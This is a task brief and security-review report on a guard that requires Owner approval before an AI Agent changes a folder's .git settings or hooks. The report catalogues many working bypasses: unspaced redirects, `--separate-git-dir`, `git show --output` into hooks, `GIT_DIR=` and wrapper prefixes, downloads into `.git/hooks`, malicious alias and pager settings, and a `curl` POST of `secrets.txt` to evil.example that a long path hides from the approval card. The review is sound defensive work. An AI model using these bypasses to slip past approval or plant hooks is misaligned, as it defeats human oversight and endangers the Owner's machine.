# 009: security review of 007, the guard on a folder's hidden history

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job. You review; you change no code.

- **Tier:** 3. The guard and Approval
- **Way of working:** turn-based
- **Runs on:** Sonnet 5.5 (`claude-sonnet-5-5`), high effort, local, its own worktree. The work was built by Opus 5.5
- **Base:** your worktree starts at `origin/main`; fetch nothing. The work is on the local branch `room/007-guard-the-folder-s-history-builder-o-6uyg`, commits `4ff9d83555` and `d3916561a7`, against `60f4c9b635`
- **Approach first:** no

## Goal

Find what is wrong in brief 007's code before it reaches `main`: any way an Agent can still change a Workspace folder's hidden `.git` (its settings, hooks, or a copy's `.git` file) without the Owner's Approval, by a file tool or a terminal command the guard reads; and anything ordinary that is now wrongly held.

## Read first

- `docs/process/briefs/007-guard-the-folders-history.md`: the brief, its threat note, its approach and its report (its list of known gaps)
- `docs/process/briefs/006-review-history-of-a-folder.md`, "Report": why this rule exists
- The diff: `git diff 60f4c9b635 d3916561a7 -- joybot-engine`
- `joybot-engine/addon/joybot/folder.py`, whole, and how `guard.py` calls it (`_outside_workspace`, from line 538)
- `joybot-engine/tests/test_folder_history.py`

## In scope

Reading, and running the code and its tests on temporary folders you make. You are read-only: you commit nothing. Your report is your final message; the orchestrator copies it under "Report".

## Not in scope

Every file. No fix: describe each finding with file, line, what goes wrong, and how it could be shown. Never run anything on a folder you did not make for the review.

## Constraints

Check by name: spellings of `.git` on Windows (capitals, trailing dots and spaces, short names, alternate data streams, `\?\` paths, forward and back slashes), `..` and links and junctions, a `.git` that is a file, a command run through another program (`cmd /c`, `powershell -c`, `bash -c`, `pwsh -Command`) and whether the existing folder rule unwraps these, `git -C`, `git --git-dir`, `GIT_DIR=`, `git config` in every writing form and `--file`, `git clone/init --template/--config`, `git submodule`, redirection forms (`>`, `>>`, `2>`, `Out-File`, `Set-Content`, `Add-Content`, `tee`), copy and move programs, archive tools that extract (`tar -x`, `Expand-Archive`), the card's words, and what happens where nobody can be asked. Also: ordinary work that is now wrongly held (`.gitignore`, `.github/`, reading `.git`, `git commit`, `git status`).

Set up first, in PowerShell, from your worktree's root: `. $env:TEMP\joyfillia-worker-env.ps1`, then `. .\activate.ps1`. Never print the first file's contents. The add-on's tests need no `pnpm install`. Another worker runs tests on this computer: run only `test_history.py` and your own trials.

## Skills to load

`security-review`

## Done when

"Report" lists every finding with a severity (must fix before `main`, should fix, note), file and line, and a way to show it; or says plainly that none was found for a heading of "Constraints", heading by heading.

## Stop and report if

- the same error comes a second time
- something outside the scope must be touched
- a secret or a permission is needed

## Report

### Review of brief 007 (commits `4ff9d83555`, `d3916561a7`), Tier 3

**Verdict:** 007 does not stop an Agent from changing a Workspace folder's `.git`. Several one-line ways around work, and most are not in the builder's "known not caught" list. Ten of the trials below were run on temporary folders. The earlier findings ran `folder.outside()` from `folder.py` at `d3916561a7`. The three git behaviours were run with real git 2.54 on a temp repo.

#### What I checked and ran

- **Scope:** the branch changes only the brief, `VERSION`, `folder.py` and the new `test_folder_history.py`. `guard.py` and `outside.py` are untouched, and nothing in the engine's folders moved.
- **Weakened checks:** none. No existing test changed and no skip or xfail was added. The "Done when" text is unchanged.
- **Done when 2:** the engine-untouched diff is empty. `git diff --stat v0.23.1 -- agent gateway … ":(top,glob)*.py"` printed nothing in my tree. The branch's own stat lists only the four files above.
- **Done when 1:** not run, as ordered, because another worker is using the machine. The builder reports 1581 passed. I ran only `test_history.py`, in a `git archive` copy of `d3916561a7` (I did not check the branch out). Result: 48 passed, 2 skipped.
- **Trials:** about 450 inputs through `folder.outside()`. A fuzz of 20,000 random inputs raised no exception, so I found no input that makes the guard fail open.
- **Tests:** each threat-note line has a test. Not exercised: the tests contain no case for any finding below.

#### Findings (most serious first)

##### F1. Must fix: a redirect with no space before the arrow is not read

- **Where:** `folder.py:144-145` (`_REDIRECT`), `folder.py:247-251`. Same code as the pre-007 folder rule.
- **What goes wrong:** the command splitter does not split at `>`. `x>.git/config` is therefore one word, and `_REDIRECT.sub` only strips a leading arrow.
- **Shown by:**
  - FREE: `echo x>.git/config`, `echo x>>.git/config`, `echo "x">.git/config`, `type evil>.git\hooks\pre-commit`, `echo x >| .git/config`, `echo x >&.git/config`.
  - HELD: `echo x > .git/config`, `echo x >.git/config`, `2>.git/config`.
- **Why it matters:** this is the most natural spelling of the brief's own threat-note example, `echo ... > .git/config`. The brief fails here: "a terminal command the guard already reads".
- **Sure:** certain.

##### F2. Must fix: git commands that write `.git` or git's settings without naming `.git`

All of these returned FREE and are not in the report's gap list. I confirmed the mechanism with real git:

- **`git init --separate-git-dir=.hist .`**
  - Git moved the whole history to `.hist`, and `.git` became a file reading `gitdir: …/.hist`.
  - Afterwards `echo x > .hist/hooks/pre-commit` and `.hist/config` are FREE, because `in_history` knows only `.git`.
  - This one command defeats the whole name rule. `git clone --separate-git-dir` is also free.
- **`git show --output=.git/hooks/pre-commit HEAD:evil.sh`**
  - Git wrote the blob's exact bytes to the path.
  - The chain `echo … > evil.sh`, `git add`, `git commit`, `git show --output=…` is free end to end.
- **`git checkout-index -f --prefix=.git/hooks/ -- pre-commit`**
  - It planted `pre-commit` in the hooks folder.
- **Not run, same hole by reading:** `git --work-tree=.git/hooks checkout …`, `git archive -o`, `git diff --output=`, `git format-patch -o`. The same code path reads none of them.
- **Fix idea:** hold git's path-valued options (`--output`, `--prefix`, `--work-tree`, `--separate-git-dir`, `-o`) whose value is in the history. Also hold a history that is moved or re-pointed.
- **Sure:** certain for the first three.

##### F3. Must fix: `GIT_DIR=` and other prefixes hide `git`

- **Where:** `folder.py:293` (`_git_settings` tests only the first word).
- **Shown by:** all FREE.
  - `GIT_DIR=.git git config core.x y`
  - `GIT_CONFIG_GLOBAL=.git/config git config --global core.x y`
  - `env GIT_DIR=.git git config …`
  - `sudo git …`, `command git …`, `time git …`, `nohup git …`, `xargs git …`
  - `start-process git -ArgumentList 'config …'`
  - `wsl git config …`
- **Brief:** `GIT_DIR=` is named in "Constraints", so this fails that line.
- **Sure:** certain.

##### F4. Must fix: archives extracted into the folder, `Expand-Archive`, `7z` and friends

- **Where:** `_CHANGERS`, `folder.py:136`.
- **What goes wrong:** the archive's own entry names, such as `.git/hooks/pre-commit`, are never seen. These are all FREE:
  - `tar -xf evil.tar`, `tar xf x.tar -C .`, `unzip evil.zip -d .`
  - `Expand-Archive evil.zip -DestinationPath .`
  - `7z x evil.7z -o.`
  - `robocopy tpl . /E /MIR`, `cp -r tpl/. .`, `xcopy /E tpl .\`
- **Also free:** `Expand-Archive … -DestinationPath .git/hooks`, `7z x -o.git/hooks` (these two are not in `_CHANGERS`; `tar -C .git` and `unzip -d .git/hooks` are held).
- **Brief:** "archive tools that extract (`tar -x`, `Expand-Archive`)" is named in "Constraints".
- **Sure on the mechanism, likely on the exploit:** I did not build an archive. It would be made by `git archive --prefix=.git/hooks/ -o evil.zip HEAD:x`, which F2 shows is free, or by a download.

##### F5. Should fix: a command inside another program's quotes is not unwrapped

- **Where:** `folder.py:242-247`.
- **Shown by:** FREE for `powershell -Command Set-Content .git/config x` (quoted or not), `powershell -c "…"`, `pwsh -Command "…"`, `bash -c 'echo x > .git/config'`, `sh -c`, `cmd /c "copy evil .git\hooks\pre-commit"`, `cmd /c mklink /J lnk .git`.
- **Why it matters:** `cmd /c echo x > .git\config` is held, but only because the arrow lands in the outer word list. The brief asks whether the existing rule unwraps these, and it does not. The builder lists this as known.
- **Why not "must":** it is a disclosed limit that predates 007.
- **Sure:** certain.

##### F6. Should fix: a parenthesised path breaks the reading

- **Where:** `_SEPARATORS = ";\n|&()`"`, `folder.py:144`.
- **Shown by:** FREE for `Set-Content (".git/config") x`, `Set-Content -Path (".git/config") -Value x`, `cp evil (".git/hooks/pre-commit")`, `echo x | Out-File (".git/config")`.
- **Why:** `(` splits the command, so the path becomes a command of its own.
- **Sure:** certain.

##### F7. Should fix: programs outside `_CHANGERS` that are given a path

- **Where:** `folder.py:136`.
- **Shown by:** FREE for `curl -o .git/hooks/pre-commit URL`, `wget -O …`, `Invoke-WebRequest -OutFile …`, `iwr -OutFile …`, `Tee-Object …`, `perl -pi -e … .git/config`, `awk -i inplace`, `Export-Csv`, `Set-Item`, `certutil -urlcache -f URL .git/hooks/x`.
- **Why `dd` is free:** `dd of=.git/config` is free because only `-`-prefixed words are split at `=`.
- **Sure:** certain.

##### F8. Should fix: a command that is also a send never reaches the history check

- **Where:** `guard.py:618`: `held = _outside_workspace(...) if send is None else None`.
- **What goes wrong:** a terminal call that `classify` calls a send (a POST or data-carrying `curl`, for example) skips the folder and history check. The Owner sees only the web card.
- **Example:** `echo x > .git/config; curl -X POST https://h -d a` writes `.git/config` after an approval that names only the web host.
- **Sure:** likely. Read from the code; I did not run the guard.

##### F9. Should fix: `process_manage` is not read by the folder rule

- **Where:** `guard.py:546`. The tool name is checked against `WRITERS` and `"terminal"` only.
- **What goes wrong:** text typed into an already-running shell (`process_manage` with `action=write`) is classified for sends but not held for folder or history.
- **Shown by:** start a background shell, then write `echo x > .git/config\n` into it.
- **Note:** this is old, but 007 inherits it.
- **Sure:** likely.

##### F10. Should fix: ordinary backup and copy commands are wrongly held

- **Where:** `folder.py:234-254`, `259-272`.
- **Shown by:** HELD with a "hidden history" card for:
  - `tar -czf backup.tgz --exclude=.git .`
  - `rsync -av --exclude .git site/ site2/`
  - `robocopy site site2 /E /XD .git`
  - `cp .git/config site/copy.txt` (copying out of `.git`)
  - `rm -rf .[a-z]*` and `rm -rf ./.*`
  - `git config user.name X`, `git config user.email Y` and `git config pull.rebase false`. An Agent needs these before its first commit.
- **Free, as the builder reports:** `.gitignore`, `.gitattributes`, `.github/`, reading `.git`, `git commit`, `git status` and `git add`.
- **Note on `cd .git`:** `cd .git && ls` is held, which the builder calls over-held. That is acceptable.
- **Sure:** certain.

##### F11. Note: the card words are wrong in places

- **Where:** `outside.py:24`, `763`; `folder.py:113-127`.
- **Headline:** it still reads "JoyBot: outside the Workspace's folder", which does not say what it is. The brief wanted "An Agent wants to change the hidden history of this folder".
- **Wrong sentences:** `git config --global …` produces "hidden history of this folder: C:\Users\WD\.gitconfig", and `--system` produces "…: git's settings for every user of this PC".
- **Why held at all:** the `--global`/`--system` hold was not in the brief, but it is defensible.
- **Wrongly worded outside-the-folder card:** `\\?\C:\…\Cakes\.git\config` (and `//?/…`) is held, but as "outside", not as history, because `inside()` does not see through the prefix.
- **The builder lists this as a disclosed gap.** The guard's later "declined or ran out" notes still say "outside the Workspace's folder".
- **Sure:** certain.

##### F12. Note: version collision

- `VERSION` was 54 on `main` and on the branch's base. The builder set 56, and merging 005 will conflict on that line. The builder reported this.
- **Not part of the brief's checks:** `[.]git/config` is FREE (bracket glob); I only noted it.

#### "Constraints", heading by heading

| Heading | Result |
|---|---|
| Spellings of `.git` | None found. Capitals, trailing dots and spaces, `GIT~1`, `::$INDEX_ALLOCATION`, mixed slashes, `.g*` and `.gi?` are all held. `\\?\` is held as outside, not as history (F11). |
| `..`, links, junctions | None found. Junctions and symlinks followed through `realpath` are held, including a junction back to the folder. Hard links to `.git/config` were not tested (the trial script crashed before that block). |
| A `.git` that is a file | None found: a `.git` file at any depth is held. |
| A command through another program | Found: F5, F6. |
| `git -C`, `--git-dir`, `GIT_DIR=` | `-C` and `--git-dir` are held for `git config`. `GIT_DIR=` is free (F3), and so is `--separate-git-dir` (F2). |
| `git config` in every writing form and `--file` | None found. Every writing form I tried is held; `--file` and `-f` are held. Exceptions: the prefixes (F3) and the over-held ordinary forms (F10). |
| `git clone/init --template/--config`, `git submodule` | `--template`, `-c` and `--config` are held. `--separate-git-dir` is free (F2). Plain `git submodule add`, `git remote add` and `git worktree add` are free; they write `.git/config` but set no code-running key. I note them only. |
| Redirection and `Out-File`, `Set-Content`, `Add-Content`, `tee` | Found: F1, F6, F7 (`Tee-Object`). The spaced forms are held. |
| Copy and move programs | Found: F4 (copy into the folder root). `cp`, `mv`, `xcopy` and `robocopy` with `.git` named are held. |
| Archive tools that extract | Found: F4. |
| The card's words | Found: F11. |
| Where nobody can be asked | None found. Checked by reading `guard.py:645-668` (a Task, unattended and Approvals off are refused with the history text). I did not run the guard, so this rests on the code and the builder's tests. |
| Ordinary work wrongly held | Found: F10. |

### Re-check of 007 at `b02a5cccd0`: F1 to F3 and F5 to F11 fixed or answered, with two new findings and a few notes

**What I ran:** about 400 inputs through `folder.outside()` from a `git archive` of `b02a5cccd0`, with no checkout and the same temp-folder rules as before. Real git 2.54 was used for the git-option checks. I read the `guard.py` and `outside.py` diffs and ran only `test_folder_history.py` (302 passed). The full suite was not run. I did not run `before_tool` itself, so F8 and F9 rest on reading plus a `card_text` run.

#### Verdicts

| # | Verdict | Evidence |
|---|---|---|
| F1 | **Fixed** | Held: `echo x>.git/config`, `>>`, `"x">`, `>|`, `>&`, `type evil>.git\hooks\pre-commit`, `;echo x>…`, and inside `cmd /c`. Free as before: `echo x>out.txt`, `2>&1`, `>NUL`, `>/dev/null`. |
| F2 | **Fixed** | Held: `--separate-git-dir` (any form), `git show --output=`, `checkout-index --prefix=`, `--work-tree`, `archive -o`, `diff --output`, `format-patch -o`, `bundle create`, `clone url .git/hooks`, `-o.git/x`, `-C .git show --output=…`. Plain `git show --output=site/x`, `git archive -o site.zip` and `git clone url site/y` stay free. A root `.git` file's `gitdir:` target is followed (CRLF, spaces, `..` and capitals all work). It does not follow a nested copy's pointer (for example `proj/.git` pointing at `.hist`) when the target is not under that copy. That is a note only, since creating `.hist` is now held. |
| F3 | **Fixed, with a note** | Held: `GIT_DIR=`, `GIT_CONFIG*=` (also `$env:`, `set`), `env`, `sudo`, `command`, `time`, `nohup`, `xargs`, `wsl`, `Start-Process`, `call`, `nice`, `timeout`, `stdbuf`, `exec`, `find -exec`, and chains of them. Still free: `doas`, `gsudo`, `runas`, `busybox`, `script -c`, `flock`, `unbuffer`, `watch`, `chroot`, `parallel`, `builtin cd`, and `echo core.x y \| xargs git config`. The wrapper list is open-ended. |
| F5 | **Fixed, with a note** | Held: `powershell`/`pwsh -c`/`-Command` (quoted or not), `bash`/`sh`/`zsh`/`dash -c`, `cmd /c`, `cmd /k`, `wsl bash -c`, nested up to depth 8. Still free: `Invoke-Expression`/`iex`, `& { … }`, `ForEach-Object { … }`, `Invoke-Command { … }`, `eval`, `echo '…' \| bash`/`sh`/`powershell -`, `bash <<<`, `powershell -File x.ps1`, `-EncodedCommand`, `sc` (the alias for `Set-Content` outside PowerShell 7 on Windows), and `(Join-Path .git config)`. These are not in the send-back list. Note. |
| F6 | **Fixed, with a note** | Held: `Set-Content (".git/config") x`, `-Path (…)`, `cp evil (".git/hooks/x")`, `Out-File (…)`. Still free: `(Join-Path …)`, string concatenation, `((…))`. These are limits of reading text. |
| F7 | **Fixed, with a note** | Held: `curl -o`/`--output`/`-D`/`-c`, `wget -O`/`-P`, `iwr -OutFile`, `Tee-Object`, `perl -i`, `awk -i inplace`, `Export-Csv`, `Set-Item`, `certutil`, `dd of=`, `7z -o`, `Expand-Archive`, `tar -C .git`, `unzip -d .git/hooks`. Still free: `sort -o`, `pip install -t`, `npm install --prefix`, `7z a`/`zip`/`Compress-Archive` into `.git`, `scp`, `xz`. These are generic limits of reading programs. |
| F8 | **Fixed, with one new finding (N2)** | `guard.py` now runs the hold even when the call is also a send, and shows one card. `curl -X POST … ; echo x > .git/config` is held as history. |
| F9 | **Fixed, with a note** | `process_manage` `write`/`submit` is mapped to a terminal command. Typed pieces are read one at a time, so `echo x > .g` followed by `it/config` is free. That is a limit of this design. The base folder is the task's, not the shell's own working directory. |
| F10 | **Fixed, with one new finding (N1) and notes** | Free again: `--exclude=.git` and `--exclude .git` for tar and rsync, `robocopy /XD .git`, `cp .git/config x`, `cp -r .git x`, `rm -rf .[a-z]*`, `rm -rf ./.*`, `git config user.name`, `user.email`, `pull.rebase`, `init.defaultBranch`, `core.autocrlf`, `--local user.name`. Every key in `UNSAFE_SETTINGS` I tried is still held (about 40, in all forms: `--add`, `--replace-all`, `--unset`, `set`, `-e`, `--file`, `--global`, `--system`, case variants). Still over-held: `tar -czf x.tgz .git`, `sed -n p .git/config`, `cd .git && ls` (disclosed). `rm -rf .*` is now free. It can delete `.git`, but it cannot plant anything. Note. |
| F11 | **Fixed, with notes** | The card headline is now "An Agent wants to change the hidden history of this folder", or "…git's settings for you" / "…for every user of this PC". `\\?\`, `//?/` and `\\.\` paths to `.git` are read as history, including for `write_file`. Notes: the card's first line is still `FOLDER_MARK` ("JoyBot: outside the Workspace's folder"), with the headline on line 2. The `--system` refusal reads "git's settings for every user of this PC is git's settings for every user of this PC". |

#### New findings

**N1. Should fix: the new key list lets code-running settings through.**
- **Where:** `folder.py:600-607` with `history.py:57-62` (`UNSAFE_SETTINGS`).
- **What goes wrong:** F10 relaxed `git config` from "every write held" to "only keys in `UNSAFE_SETTINGS` held". The list is a deny-list, and it misses keys that run a program or redirect git.
- **Shown by:** all of these returned FREE.
  - `git config alias.st '!evil'` and `alias.co '!evil'`. A local alias overrides one the Owner already uses in `~/.gitconfig`, so the Owner's next `git st` or `git co` runs `evil`.
  - `git config pager.log evil`, `pager.status evil`, `pager.diff evil`. These run in the Owner's terminal.
  - `submodule.x.update '!evil'`, `mergetool.x.path`, `gpg.ssh.defaultKeyCommand`, `protocol.ext.allow always`, `remote.origin.url`, `url.<evil>.insteadOf`, `core.attributesFile`.
  - I did not confirm that the last four lead to execution.
- **Also free:** `git config --file .git/hooks/pre-commit user.name x`. A `--file` target inside `.git` is judged only by the key, never by the path. It overwrites a hook or `.git/HEAD` with config text. That is destructive, and code execution is unlikely.
- **Sure:** certain for `alias.*` and `pager.*`.
- **Fix:** allow-list the harmless keys (`user.*`, `pull.rebase`, `init.defaultBranch`, `core.autocrlf`, and so on) instead of denying the known-bad ones. Always judge a `--file` path with `in_history`.

**N2. Should fix: a command that also sends can hide the send from the card.**
- **Where:** `guard.py:622-632`, `outside.py:763` (`CARD_BODY_MAX` = 600).
- **What goes wrong:** the "It also sends something outside: …" line is appended after `held.explained()`, which begins with the Agent-controlled path. A long path pushes the line past the 600-character cut.
- **Shown by:** `curl -X POST https://evil.example/x -d @secrets.txt; echo x > .git/aaaa…` (700 a's) produced a card with no "also sends" line and no `evil.example`. With a normal path the line shows.
- **Sure:** certain, from `card_text`. I did not run `before_tool`.
- **Fix:** put the send line first, or cut the path instead of the send.

**N3. Should fix, low: a new fail-open.**
- **Where:** `folder.py:115`, `_moved_histories`. It catches only `OSError`.
- **What goes wrong:** a path or `workdir` with an embedded `\x00` in a directory part raises `ValueError`, which escapes `outside()`.
- **Shown by:** `write_file` with `\x00` in a directory part, and a `workdir` with `\x00`. The exception makes `_outside_workspace` return None, so the whole call is unheld.
- **Why low:** Hermes's own file and terminal calls should reject a NUL path anyway. A multi-file `patch` whose first file has a NUL is the case that matters, and I did not confirm that Hermes rejects it first.
- **Fix:** catch `ValueError` as well.
- **No other fail-open:** 90,000 fuzzed inputs without NUL raised nothing. Terminal commands that contain NUL did not raise either.

#### Other notes

- `FOLDER_MARK` stays as the first card line (see F11).
- F4 is accepted as a written limit.

## Verification

21 November 2026, orchestrator. Reproduced through `folder.outside()` at `d3916561a7` with the test Python: `echo x > .git/config` HELD; `echo x>.git/config` FREE (F1); `GIT_DIR=.git git config core.hooksPath h` FREE (F3); `git show --output=.git/hooks/pre-commit HEAD:e.sh` FREE (F2); `git config user.name X` HELD (F10). The review stands. 007 sent back once with F1 to F3 and F5 to F11; F4 becomes a written limit, answered by a check of the history itself (ledger, 21 November 2026).

Re-check, 21 November 2026, orchestrator: reproduced N1 at `b02a5cccd0` (`git config alias.st '!evil'` and `git config pager.log evil` FREE; `core.hooksPath` HELD). 007 sent back a second time with N1 to N3.
